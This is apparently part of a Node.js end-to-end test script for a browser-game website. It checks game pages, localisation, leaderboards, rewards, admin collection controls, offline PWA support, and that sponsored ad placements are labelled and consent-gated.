ok('new originals localized (es)', (await get('/games/orbit-catch?lang=es')).text.includes('Defiende la estación'));
ok('originals library keeps older originals', (await get('/original-games')).text.includes('Orbit Catch') && (await get('/original-games')).text.includes('Brick Storm'));

if (AUTHED) {
  for (const slug of ['orbit-catch', 'brick-storm']) {
    const pp = await get(`/play/${slug}`);
    ok(`new original ${slug} play page live`, pp.status === 200 && pp.text.includes(slug));
  }
  {
    const fs = await import('node:fs');
    const gc = fs.readFileSync('src/components/games/GameCanvas.tsx', 'utf8');
    const engines = ['memory-grid', 'numfuse', 'pixel-trail', 'neon-lane', 'shadow-dash', 'jewel-quest', 'nitro-street', 'orbit-catch', 'brick-storm'];
    for (const k of engines) {
      ok(`engine ${k} registered in MODULES`, gc.includes(`import('@/games/engines/${k}')`) && fs.existsSync(`src/games/engines/${k}.ts`));
    }
  }
  const ps = await post('/api/play-sessions', { slug: 'orbit-catch', score: 120, durationSec: 8 });
  const meN = JSON.parse((await get('/api/profile')).text);
  const lbN = await get('/api/leaderboard?slug=orbit-catch');
  ok('new original records real sessions + leaderboard', ps.status === 200 && lbN.text.includes(meN.user.username));
}


/* ---------- R111: PWA manifest + app identity assets ---------- */
{
  const mf = await get('/manifest.webmanifest');
  ok('web manifest served', mf.status === 200 && mf.text.includes('GameVerse') && mf.text.includes('maskable'));
  const ic = await get('/icons/icon-192.png');
  ok('PWA icon served', ic.status === 200);
}


/* ---------- R111b: direct APK download link ---------- */
{
  const ap = await get('/dl/gameverse-2.7.0.apk');
  ok('direct APK download served', ap.status === 200);
}


/* ---------- R113: achievements catalog, progress & unlock toast payload ---------- */
{
  const ap = await get('/achievements');
  ok('achievements catalog live', ap.status === 200 && ap.text.includes('Welcome') && ap.text.includes('holders'));
  ok('achievements localized (ar)', (await get('/achievements?lang=ar')).text.includes('الإنجازات'));
  ok('new badges in catalog', ap.text.includes('ach-card-original-fan') && ap.text.includes('ach-card-marathoner'));
}

if (AUTHED) {
  const pr = await post('/api/play-sessions', { slug: 'numfuse', score: 5, durationSec: 3 });
  const pj = JSON.parse(pr.text);
  ok('play-sessions returns awarded array', pr.status === 200 && Array.isArray(pj.awarded));
  const ap2 = await get('/achievements');
  ok('earned badge marked on catalog', ap2.text.includes('ach-earned-first-play'));
}


/* ---------- R114: daily rewards, streaks & global edge ---------- */
{
  const ping = await get('/api/edge/ping');
  ok('edge ping reports region', ping.status === 200 && JSON.parse(ping.text).region !== undefined);
  const cov = await get('/covers/orbit-catch.jpg');
  ok('covers immutable-cached at CDN', cov.status === 200 && String(cov.headers.get('cache-control')).includes('immutable'));
  const rwAnon = await fetch(BASE + '/api/rewards');
  ok('rewards status requires auth', rwAnon.status === 401);
}

if (AUTHED) {
  const st1 = await get('/api/rewards');
  ok('rewards status shape', st1.status === 200 && JSON.parse(st1.text).canClaim !== undefined);
  const pre = JSON.parse(st1.text);
  const c1 = await post('/api/rewards/claim', {});
  const c2 = await post('/api/rewards/claim', {});
  ok('daily claim once then 409', pre.canClaim ? (c1.status === 200 && c2.status === 409) : (c1.status === 409 && c2.status === 409));
  const st2 = JSON.parse((await get('/api/rewards')).text);
  ok('streak/points recorded', st2.points > 0 && st2.current >= 1 && st2.canClaim === false);
  const pf = await get('/profile');
  ok('profile shows rewards panel', pf.text.includes('rewards-panel'));
}

/* ---------- R115: real-games trio (platformer + shooter originals, SuperTux) ---------- */
for (const [slug, title] of [['pixel-peaks', 'Pixel Peaks'], ['star-siege', 'Star Siege'], ['supertux', 'SuperTux']]) {
  const gp = await get(`/games/${slug}`);
  ok(`trio page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  const st = await get('/games/supertux');
  ok('supertux is honest GPL download with official binaries', st.text.includes('GPL-3.0')
    && st.text.includes('github.com/SuperTux/supertux/releases/download/v0.7.0/SuperTux-v0.7.0-win64.msi')
    && st.text.includes('SuperTux-v0.7.0-arm64-v8a.apk'));
  ok('trio localized (es)', (await get('/games/pixel-peaks?lang=es')).text.includes('Plataformas lateral real'));
  ok('trio localized (ar)', (await get('/games/supertux?lang=ar')).text.includes('توكس'));
  const homeT = (await get('/')).text;
  ok('home surfaces the trio', homeT.includes('Pixel Peaks') && homeT.includes('Star Siege') && homeT.includes('SuperTux'));
  const og = (await get('/original-games')).text;
  ok('originals library lists new duo', og.includes('Pixel Peaks') && og.includes('Star Siege'));
  for (const c of ['/covers/pixel-peaks.jpg', '/covers/star-siege.jpg', '/covers/supertux.png']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

if (AUTHED) {
  for (const slug of ['pixel-peaks', 'star-siege']) {
    const pp = await get(`/play/${slug}`);
    ok(`${slug} play serves engine`, pp.status === 200 && pp.text.includes(`data-engine="${slug}"`));
  }
  {
    const fs = await import('node:fs');
    const gc = fs.readFileSync('src/components/games/GameCanvas.tsx', 'utf8');
    for (const k of ['pixel-peaks', 'star-siege']) {
      ok(`engine ${k} registered in MODULES`, gc.includes(`import('@/games/engines/${k}')`) && fs.existsSync(`src/games/engines/${k}.ts`));
    }
    const playPage = fs.readFileSync('src/app/play/[slug]/page.tsx', 'utf8');
    ok('new engines get touch controls', playPage.includes("'pixel-peaks', 'star-siege'"));
  }
  const meT = JSON.parse((await get('/api/profile')).text);
  const ps1 = await post('/api/play-sessions', { slug: 'pixel-peaks', score: 640, durationSec: 40 });
  const lb1 = await get('/api/leaderboard?slug=pixel-peaks');
  ok('pixel-peaks records session + leaderboard', ps1.status === 200 && lb1.text.includes(meT.user.username));
  const ps2 = await post('/api/play-sessions', { slug: 'star-siege', score: 1500, durationSec: 65 });
  const lb2 = await get('/api/leaderboard?slug=star-siege');
  ok('star-siege records session + leaderboard', ps2.status === 200 && lb2.text.includes(meT.user.username));
  const dl = await post('/api/downloads', { slug: 'supertux', assetIndex: 0 });
  const dlJ = JSON.parse(dl.text);
  ok('supertux download log returns official msi url', dl.status === 200 && dlJ.ok === true && String(dlJ.url).includes('SuperTux-v0.7.0-win64.msi'));
}

/* ---------- R116: collections, editor's picks & deterministic game-of-the-day ---------- */
{
  const cp = await get('/collections');
  ok('collections index live', cp.status === 200 && cp.text.includes('data-testid="collections-page"') && cp.text.includes('data-testid="gotd-teaser"'));
  const ec = await get('/collections/editors-picks');
  ok('editors-picks page lists curated items with notes', ec.status === 200 && ec.text.includes('data-testid="collection-items"')
    && ec.text.includes('Mindustry') && ec.text.includes('SuperTux') && ec.text.includes('data-testid="curator-note"'));
  const g1 = await get('/game-of-the-day');
  const g2 = await get('/game-of-the-day');
  const slugOf = (t2) => (t2.match(/data-gotd-slug="([^"]+)"/) || [])[1] ?? '';
  ok('game-of-the-day deterministic per day', g1.status === 200 && slugOf(g1.text) !== '' && slugOf(g1.text) === slugOf(g2.text));
  const a1 = await get('/game-of-the-day?date=2026-10-20');
  const a2 = await get('/game-of-the-day?date=2026-10-21');
  ok('archive dates resolve distinct picks', a1.status === 200 && a2.status === 200 && slugOf(a1.text) !== '' && slugOf(a1.text) !== slugOf(a2.text));
  const bad = await get('/game-of-the-day?date=nope');
  ok('invalid archive date falls back to today', bad.status === 200 && slugOf(bad.text) === slugOf(g1.text));
  ok('past picks table rendered', g1.text.includes('data-testid="gotd-page"') && (g1.text.match(/\/game-of-the-day\?date=/g) || []).length >= 7);
  const hm = (await get('/')).text;
  ok('home shows gotd banner + editors picks', hm.includes('data-testid="gotd-banner"') && hm.includes('data-testid="editors-picks"') && hm.includes('data-testid="pick-note"'));
  ok('collections localized (ar)', (await get('/collections?lang=ar')).text.includes('مختارات المحرر') && (await get('/game-of-the-day?lang=ar')).text.includes('لعبة اليوم'));
  const sm = await get('/sitemap.xml');
  ok('sitemap lists collections + gotd', sm.text.includes('/collections') && sm.text.includes('/game-of-the-day'));
  const anonAdm = await fetch(BASE + '/api/admin/collections', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ action: 'toggle', collectionSlug: 'editors-picks' }) });
  ok('collections api rejects anon', [401, 403].includes(anonAdm.status));
}

if (AUTHED) {
  const nonAdm = await fetch(BASE + '/api/admin/collections', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: COOKIE }, body: JSON.stringify({ action: 'toggle', collectionSlug: 'editors-picks' }) });
  ok('collections api rejects non-admin players', nonAdm.status === 403);
}
if (ADMIN_COOKIE) {
  const admPost = (body) => fetch(BASE + '/api/admin/collections', { method: 'POST', headers: { 'Content-Type': 'application/json', Cookie: ADMIN_COOKIE }, body: JSON.stringify(body) });
  const addR = await admPost({ action: 'add', collectionSlug: 'editors-picks', gameSlug: 'numfuse', note: 'qa temp pick' });
  const withNum = await get('/collections/editors-picks');
  ok('admin can add curated item', addR.status === 200 && withNum.text.includes('NumFuse') && withNum.text.includes('qa temp pick'));
  const rmR = await admPost({ action: 'remove', collectionSlug: 'editors-picks', gameSlug: 'numfuse' });
  const withoutNum = await get('/collections/editors-picks');
  ok('admin can remove curated item', rmR.status === 200 && !withoutNum.text.includes('qa temp pick'));
  const t1 = await admPost({ action: 'toggle', collectionSlug: 'editors-picks' });
  const hiddenIdx = await get('/collections');
  const hiddenPage = await get('/collections/editors-picks');
  ok('toggling hides collection from visitors', t1.status === 200 && !hiddenIdx.text.includes('/collections/editors-picks') && hiddenPage.status === 404);
  const t2 = await admPost({ action: 'toggle', collectionSlug: 'editors-picks' });
  const backIdx = await get('/collections');
  ok('toggling back restores collection', t2.status === 200 && backIdx.text.includes('/collections/editors-picks') && (await get('/collections/editors-picks')).status === 200);
  const admPage = await fetch(BASE + '/admin/collections', { headers: { Cookie: ADMIN_COOKIE } });
  ok('admin collections console renders', admPage.status === 200 && (await admPage.text()).includes('data-testid="admin-collections"'));
}

/* ---------- R117: strategy duo (tower defense + mini golf) ---------- */
for (const [slug, title] of [['rune-bastion', 'Rune Bastion'], ['pocket-putt', 'Pocket Putt']]) {
  const gp = await get(`/games/${slug}`);
  ok(`duo page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  ok('duo localized (es)', (await get('/games/rune-bastion?lang=es')).text.includes('Defensa de torres real'));
  ok('duo localized (ar)', (await get('/games/pocket-putt?lang=ar')).text.includes('غولف مصغّر'));
  const homeD = (await get('/')).text;
  ok('home surfaces the duo', homeD.includes('Rune Bastion') && homeD.includes('Pocket Putt'));
  const ogD = (await get('/original-games')).text;
  ok('originals library lists the duo', ogD.includes('Rune Bastion') && ogD.includes('Pocket Putt'));
  for (const c of ['/covers/rune-bastion.jpg', '/covers/pocket-putt.jpg']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

/* ---------- R118: PWA offline layer (service worker + fallback page) ---------- */
{
  const sw = await get('/sw.js');
  ok('service worker served', sw.status === 200 && String(sw.headers.get('content-type')).includes('javascript'));
  ok('sw precaches shell + offline fallback', sw.text.includes('gv-v3.8.0') && sw.text.includes("'/offline'") && sw.text.includes('/manifest.webmanifest'));
  ok('sw never caches /api/', sw.text.includes("startsWith('/api/')"));
  const off = await get('/offline');
  ok('offline page live + noindex', off.status === 200 && off.text.includes('You are offline') && off.text.includes('noindex'));
  ok('offline page localized (ar)', (await get('/offline?lang=ar')).text.includes('أنت غير متصل'));
}

/* ---------- R122: Adsterra fully removed (owner decision) — prove absence ---------- */
{
  ok('no adsterra on home', !(await get('/')).text.includes('abscloud.org'));
  ok('no adsterra on public game page', !(await get('/games/pocket-putt')).text.includes('abscloud.org'));
  ok('no adsterra on live play gate', !(await get('/play/pocket-putt')).text.includes('abscloud.org'));
}

/* ---------- R124: Axiom banner (zone AXM-0MZFMT5A) — server-gated ---------- */
{
  const homeA = (await get('/', { Cookie: 'gv_consent=granted' })).text;
  ok('axiom zone + loader on home (consented)', homeA.includes('axiom-ad-AXM-0MZFMT5A') && homeA.includes('cdn.axiomads.io'));
  ok('axiom zone on public game page (consented)', (await get('/games/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('axiom-ad-AXM-0MZFMT5A'));
  ok('no axiom on live play gate', !(await get('/play/pocket-putt')).text.includes('axiom-ad-'));
}

/* ---------- R127: Perch direct ad space (dg9w5vekfb) — same server gate ---------- */
{
  const homeP = (await get('/', { Cookie: 'gv_consent=granted' })).text;
  ok('perch space mounts on home (consented)', homeP.includes('data-perch-space="dg9w5vekfb"'));
  ok('perch space on public game page (consented)', (await get('/games/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('data-perch-space'));
  ok('no perch on live play gate', !(await get('/play/pocket-putt')).text.includes('data-perch-space'));
}

/* ---------- R128: TinyAdz loader (apitiny site 6ada88a5) — same server gate ---------- */
{
  const homeT = (await get('/', { Cookie: 'gv_consent=granted' })).text;
  ok('tinyadz loader + site id on home (consented)', homeT.includes('cdn.apitiny.net/scripts/v2.0/main.js') && homeT.includes('6ada88a5de32f6fb561b2e00'));
  ok('tinyadz loader on public game page (consented)', (await get('/games/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('apitiny'));
  ok('no tinyadz on live play gate', !(await get('/play/pocket-putt')).text.includes('apitiny'));
}

/* ---------- R129: owner-supplied sponsored SmartLink — visible, labelled, click-only ---------- */
{
  const sponsoredUrl = 'https://data527.click/adee56bbb067f9a687eb/403f544be4/?placementName=defaultgameverse';
  const homeS = (await get('/', { Cookie: 'gv_consent=granted' })).text;
  ok('sponsored link visible on home (consented)', homeS.includes('data-testid="sponsored-link-ad"') && homeS.includes(sponsoredUrl) && homeS.includes('Open sponsored link'));
  ok('sponsored link Arabic label', (await get('/?lang=ar', { Cookie: 'gv_consent=granted' })).text.includes('رابط إعلاني خارجي'));
  ok('sponsored link on public game page (consented)', (await get('/games/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('data-sponsored-link="data527-defaultgameverse"'));
  ok('no sponsored link when consent denied', !(await get('/', { Cookie: 'gv_consent=denied' })).text.includes('data527.click'));
  ok('no sponsored link on live play gate', !(await get('/play/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('data527.click'));
  ok('no sponsored link on login', !(await get('/login', { Cookie: 'gv_consent=granted' })).text.includes('data527.click'));
  ok('privacy discloses sponsored external links', (await get('/privacy')).text.includes('three clearly labelled sponsored external links'));
}

/* ---------- R130: owner-supplied 300x600 sponsored banner — visible, isolated, gated ---------- */
{
  const homeB = (await get('/', { Cookie: 'gv_consent=granted' })).text;
  ok('sponsored banner visible on home (consented)', homeB.includes('data-testid="sponsored-banner-ad"') && homeB.includes('src="/sponsored-banner"') && homeB.includes('data-sponsored-banner="data527-5633dc1d78"'));
  ok('sponsored banner Arabic label', (await get('/?lang=ar', { Cookie: 'gv_consent=granted' })).text.includes('لافتة إعلانية'));
  ok('sponsored banner on public game page (consented)', (await get('/games/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('src="/sponsored-banner"'));
  ok('no sponsored banner when consent denied', !(await get('/', { Cookie: 'gv_consent=denied' })).text.includes('src="/sponsored-banner"'));
  ok('no sponsored banner on live play gate', !(await get('/play/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('src="/sponsored-banner"'));
  ok('no sponsored banner on login', !(await get('/login', { Cookie: 'gv_consent=granted' })).text.includes('src="/sponsored-banner"'));
  const frame = await get('/sponsored-banner', { Cookie: 'gv_consent=granted' });
  ok('sponsored banner isolated tag document', frame.status === 200 && frame.text.includes('class="p5633dc1d78"') && frame.text.includes('placementName=gameverse') && frame.text.includes('https://data527.click/js/responsive.js'));
  const deniedFrame = await get('/sponsored-banner', { Cookie: 'gv_consent=denied' });
  ok('sponsored banner tag blocked when consent denied', deniedFrame.status === 200 && !deniedFrame.text.includes('data527.click'));
  ok('privacy discloses sponsored banner isolation', (await get('/privacy')).text.includes('300×600 Advertica banner') && (await get('/privacy')).text.includes('sandboxed isolated frame'));
  ok('terms discloses sponsored placements', (await get('/terms')).text.includes('clearly labelled owner-chosen sponsored placements'));
}

/* ---------- R131: interactive sponsored entry link — visible, in-flow, click-only ---------- */
{
  const interactiveUrl = 'https://asiafilm.org/4/93b6e4001288bfcecf3d17af414f52bf';
  const homeI = (await get('/', { Cookie: 'gv_consent=granted' })).text;
  ok('interactive sponsored entry link visible on home (consented)', homeI.includes('data-testid="interactive-sponsored-link-ad"') && homeI.includes(interactiveUrl) && homeI.includes('Open interactive ad'));
  ok('interactive sponsored entry link Arabic label', (await get('/?lang=ar', { Cookie: 'gv_consent=granted' })).text.includes('رابط إعلاني تفاعلي'));
  ok('interactive sponsored entry link on public game page (consented)', (await get('/games/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('data-sponsored-link="asiafilm-93b6e400"'));
  ok('previous sponsored placements remain visible with R131', homeI.includes('data-testid="sponsored-link-ad"') && homeI.includes('data-testid="sponsored-banner-ad"') && homeI.includes('data-perch-space') && homeI.includes('cdn.apitiny.net/scripts/v2.0/main.js'));
  ok('no interactive sponsored link when consent denied', !(await get('/', { Cookie: 'gv_consent=denied' })).text.includes('asiafilm.org'));
  ok('no interactive sponsored link on live play gate', !(await get('/play/pocket-putt', { Cookie: 'gv_consent=granted' })).text.includes('asiafilm.org'));
  ok('no interactive sponsored link on login', !(await get('/login', { Cookie: 'gv_consent=granted' })).text.includes('asiafilm.org'));
  ok('no interactive sponsored link in native app shell', !(await get('/', { Cookie: 'gv_consent=granted', 'User-Agent': 'GameVerseApp/1.0' })).text.includes('asiafilm.org'));
  ok('interactive destination is not loaded as script or iframe', !homeI.includes('<script src="https://asiafilm.org') && !homeI.includes('<iframe src="https://asiafilm.org'));
}

/* ---------- R132: large sponsored showcase — page-sized, in-flow, never a gate ---------- */
{
  const granted = { Cookie: 'gv_consent=granted' };
  const homeShow = (await get('/', granted)).text;
  const showcaseIndex = homeShow.indexOf('data-testid="sponsored-showcase"');
  const mainIndex = homeShow.indexOf('<main id="main"');
  ok('large sponsored showcase visible before home content', showcaseIndex >= 0 && mainIndex > showcaseIndex && homeShow.includes('Large sponsored page'));
  ok('sponsored showcase uses large banner stage', homeShow.includes('data-sponsored-banner-stage="large"') && homeShow.includes('max-width:600px'));
  ok('sponsored showcase consolidates previous placements', homeShow.includes('data-testid="sponsored-link-ad"') && homeShow.includes('data-testid="interactive-sponsored-link-ad"') && homeShow.includes('data-testid="sponsored-banner-ad"'));
  ok('sponsored showcase warns buttons are not official Play or Download', homeShow.includes('Their buttons are not GameVerse Play or Download buttons'));
  ok('sponsored showcase Arabic warning and title', (await get('/?lang=ar', granted)).text.includes('صفحة إعلانية كبيرة') && (await get('/?lang=ar', granted)).text.includes('ليست أزرار لعب أو تنزيل رسمية'));
  ok('sponsored showcase has bypass Continue links', homeShow.includes('data-sponsored-continue="top"') && homeShow.includes('data-sponsored-continue="bottom"') && homeShow.includes('href="#main"'));
  ok('large sponsored showcase on game detail browsing page', (await get('/games/pocket-putt', granted)).text.includes('data-testid="sponsored-showcase"'));
  ok('large sponsored showcase on downloads browsing page', (await get('/downloads', granted)).text.includes('data-testid="sponsored-showcase"'));
  ok('large sponsored showcase on games library', (await get('/games', granted)).text.includes('data-testid="sponsored-showcase"'));
  const privacyShow = (await get('/privacy', granted)).text;
  ok('non-showcase public pages keep large bottom banner only once per layout branch', !privacyShow.includes('data-testid="sponsored-showcase"') && privacyShow.includes('data-testid="sponsored-banner-ad"'));
  ok('no sponsored showcase when consent denied', !(await get('/', { Cookie: 'gv_consent=denied' })).text.includes('data-testid="sponsored-showcase"'));
  ok('no sponsored showcase on login', !(await get('/login', granted)).text.includes('data-testid="sponsored-showcase"'));
  ok('no sponsored showcase on live play gate', !(await get('/play/pocket-putt', granted)).text.includes('data-testid="sponsored-showcase"'));
  ok('no sponsored showcase in native app shell', !(await get('/', { ...granted, 'User-Agent': 'GameVerseApp/1.0' })).text.includes('data-testid="sponsored-showcase"'));
  ok('terms discloses bypassable large sponsored showcase', (await get('/terms')).text.includes('large sponsored showcase before the main content') && (await get('/terms')).text.includes('never require clicking an ad'));
}

/* ---------- R133: second owner-directed interactive sponsored link ---------- */
{
  const granted = { Cookie: 'gv_consent=granted' };
  const secondUrl = 'https://asiafilm.org/4/d843600d7632a988c35ed51802fa84db';
  const homeSecond = (await get('/', granted)).text;
  ok('second interactive sponsored link visible in home showcase', homeSecond.includes('data-testid="interactive-sponsored-link-ad-2"') && homeSecond.includes(secondUrl) && homeSecond.includes('data-sponsored-link="asiafilm-d843600d"'));
  ok('second interactive sponsored link keeps first placement visible', homeSecond.includes('data-testid="interactive-sponsored-link-ad"') && homeSecond.includes('https://asiafilm.org/4/93b6e4001288bfcecf3d17af414f52bf'));
  ok('second interactive sponsored link on game detail browsing page', (await get('/games/pocket-putt', granted)).text.includes(secondUrl));
  ok('second interactive sponsored link on downloads browsing page', (await get('/downloads', granted)).text.includes(secondUrl));
  ok('second interactive sponsored link on non-showcase public page', (await get('/privacy', granted)).text.includes(secondUrl));
  ok('second interactive sponsored link Arabic label', (await get('/?lang=ar', granted)).text.includes(secondUrl) && (await get('/?lang=ar', granted)).text.includes('افتح الإعلان التفاعلي'));
  ok('no second interactive sponsored link when consent denied', !(await get('/', { Cookie: 'gv_consent=denied' })).text.includes(secondUrl));
  ok('no second interactive sponsored link on login', !(await get('/login', granted)).text.includes(secondUrl));
  ok('no second interactive sponsored link on live play gate', !(await get('/play/pocket-putt', granted)).text.includes(secondUrl));
  ok('no second interactive sponsored link in native app shell', !(await get('/', { ...granted, 'User-Agent': 'GameVerseApp/1.0' })).text.includes(secondUrl));
  ok('second interactive destination is not loaded as script or iframe', !homeSecond.includes(`<script src="${secondUrl}`) && !homeSecond.includes(`<iframe src="${secondUrl}`));
  ok('privacy counts three sponsored external links', (await get('/privacy')).text.includes('three clearly labelled sponsored external links'));
}

/* ---------- R120: survivor + sokoban originals ---------- */
for (const [slug, title] of [['nova-horde', 'Nova Horde'], ['crate-courier', 'Crate Courier']]) {
  const gp = await get(`/games/${slug}`);
  ok(`duo page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  ok('duo localized (es)', (await get('/games/nova-horde?lang=es')).text.includes('Supervivencia bullet-heaven'));
  ok('duo localized (ar)', (await get('/games/crate-courier?lang=ar')).text.includes('سوكوبان'));
  const homeD = (await get('/')).text;
  ok('home surfaces the duo', homeD.includes('Nova Horde') && homeD.includes('Crate Courier'));
  const ogD = (await get('/original-games')).text;
  ok('originals library lists the duo', ogD.includes('Nova Horde') && ogD.includes('Crate Courier'));
  for (const c of ['/covers/nova-horde.jpg', '/covers/crate-courier.jpg']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

/* ---------- R121: pinball + artillery originals ---------- */
for (const [slug, title] of [['silver-tilt', 'Silver Tilt'], ['dune-duel', 'Dune Duel']]) {
  const gp = await get(`/games/${slug}`);
  ok(`duo page ${slug} live`, gp.status === 200 && gp.text.includes(title));
}
{
  ok('duo localized (es)', (await get('/games/silver-tilt?lang=es')).text.includes('Pinball real'));
  ok('duo localized (ar)', (await get('/games/dune-duel?lang=ar')).text.includes('فوهة دائمة'));
  const homeD = (await get('/')).text;
  ok('home surfaces the duo', homeD.includes('Silver Tilt') && homeD.includes('Dune Duel'));
  const ogD = (await get('/original-games')).text;
  ok('originals library lists the duo', ogD.includes('Silver Tilt') && ogD.includes('Dune Duel'));
  for (const c of ['/covers/silver-tilt.jpg', '/covers/dune-duel.jpg']) {
    const r = await get(c);
    ok(`cover ${c} served immutable`, r.status === 200 && String(r.headers.get('cache-control')).includes('immutable'));
  }
}

if (AUTHED) {
  for (const slug of ['rune-bastion', 'pocket-putt']) {
    const pp = await get(`/play/${slug}`);
    ok(`${slug} play serves engine`, pp.status === 200 && pp.text.includes(`data-engine="${slug}"`));
  }
  {
    const fs2 = await import('node:fs');
    ok('SwRegister mounted in root layout', fs2.readFileSync('src/app/layout.tsx', 'utf8').includes('<SwRegister />'));
    ok('offline fallback component wired', fs2.existsSync('src/app/offline/page.tsx') && fs2.existsSync('src/components/layout/OfflineRetry.tsx') && fs2.existsSync('public/sw.js'));
  }
  for (const slug of ['nova-horde', 'crate-courier', 'silver-tilt', 'dune-duel']) {
    const pp = await get(`/play/${slug}`);
    ok(`${slug} play serves engine`, pp.status === 200 && pp.text.includes(`data-engine="${slug}"`));
  }
  {
    const fs3 = await import('node:fs');
    for (const k of ['nova-horde', 'crate-courier', 'silver-tilt', 'dune-duel']) {
      ok(`engine ${k} registered in MODULES`, fs3.readFileSync('src/components/games/GameCanvas.tsx', 'utf8').includes(`import('@/games/engines/${k}')`) && fs3.existsSync(`src/games/engines/${k}.ts`));
    }
  }
  {
    const meD = JSON.parse((await get('/api/profile')).text);
    const ps1 = await post('/api/play-sessions', { slug: 'nova-horde', score: 2600, durationSec: 300 });
    const lb1 = await get('/api/leaderboard?slug=nova-horde');
    ok('nova-horde records session + leaderboard', ps1.status === 200 && lb1.text.includes(meD.user.username));
    const ps2 = await post('/api/play-sessions', { slug: 'crate-courier', score: 4200, durationSec: 420 });
    const lb2 = await get('/api/leaderboard?slug=crate-courier');
    ok('crate-courier records session + leaderboard', ps2.status === 200 && lb2.text.includes(meD.user.username));
    const ps3 = await post('/api/play-sessions', { slug: 'silver-tilt', score: 18750, durationSec: 210 });
    const lb3 = await get('/api/leaderboard?slug=silver-tilt');
    ok('silver-tilt records session + leaderboard', ps3.status === 200 && lb3.text.includes(meD.user.username));
    const ps4 = await post('/api/play-sessions', { slug: 'dune-duel', score: 1240, durationSec: 300 });
    const lb4 = await get('/api/leaderboard?slug=dune-duel');
    ok('dune-duel records session + leaderboard', ps4.status === 200 && lb4.text.includes(meD.user.username));
  }
  {
    const pp = await get('/play/pocket-putt');
    ok('no adsterra on live play screen (authed)', pp.status === 200 && !pp.text.includes('abscloud.org'));
    ok('no axiom on live play screen (authed)', !pp.text.includes('axiom-ad-'));
    ok('no perch on live play screen (authed)', !pp.text.includes('data-perch-space'));
    ok('no tinyadz on live play screen (authed)', !pp.text.includes('apitiny'));
    if (ADMIN_COOKIE) {
      const admRes = await fetch(BASE + '/admin', { redirect: 'manual', headers: { Cookie: ADMIN_COOKIE } });
      const admText = await admRes.text();
      ok('no adsterra on admin surface', admRes.status === 200 && !admText.includes('abscloud.org'));
      ok('no axiom on admin surface', !admText.includes('axiom-ad-'));
      ok('no perch on admin surface', !admText.includes('data-perch-space'));
      ok('no tinyadz on admin surface', !admText.includes('apitiny'));
    }
  }
  {
    const fs = await import('node:fs');
    const gc = fs.readFileSync('src/components/games/GameCanvas.tsx', 'utf8');
    for (const k of ['rune-bastion', 'pocket-putt']) {
      ok(`engine ${k} registered in MODULES`, gc.includes(`import('@/games/engines/${k}')`) && fs.existsSync(`src/games/engines/${k}.ts`));
    }
  }
  const meD = JSON.parse((await get('/api/profile')).text);
  const ps1 = await post('/api/play-sessions', { slug: 'rune-bastion', score: 1450, durationSec: 240 });
  const lb1 = await get('/api/leaderboard?slug=rune-bastion');
  ok('rune-bastion records session + leaderboard', ps1.status === 200 && lb1.text.includes(meD.user.username));
  const ps2 = await post('/api/play-sessions', { slug: 'pocket-putt', score: 1600, durationSec: 180 });
  const lb2 = await get('/api/leaderboard?slug=pocket-putt');
  ok('pocket-putt records session + leaderboard', ps2.status === 200 && lb2.text.includes(meD.user.username));
}

/* ---------- v3.12: personal For You discovery hub ---------- */
{
  const fy = await get('/for-you');
  if (!AUTHED) {
    ok('for-you requires sign-in', [302, 307].includes(fy.status) && String(fy.headers.get('location')).includes('/login'));
    ok('anon home has no personal shelf', !(await get('/')).text.includes('data-testid="for-you-home"'));
  } else {
    ok('for-you hub live for player', fy.status === 200 && fy.text.includes('data-testid="for-you-page"') && fy.text.includes('data-testid="for-you-dashboard"'));
    ok('for-you shows real activity stats', fy.text.includes('data-testid="for-you-stats"') && fy.text.includes('Continue playing') && fy.text.includes('Recommended next'));
    ok('for-you exposes backlog shelf', fy.text.includes('data-testid="for-you-backlog"') && fy.text.includes('Favorites waiting for a first run'));
    const fyHome = await get('/');
    ok('signed-in home has personal shelf', fyHome.text.includes('data-testid="for-you-home"') && fyHome.text.includes('/for-you'));
    const fyAr = await get('/for-you', { Cookie: 'gv_lang=ar' });
    ok('for-you localized (ar)', fyAr.text.includes('لك خصيصاً') && fyAr.text.includes('تابع اللعب'));
  }
}

console.log(`\n${pass} passed, ${fail} failed (${AUTHED ? 'authed' : 'anon'})`);
process.exit(fail ? 1 : 0);
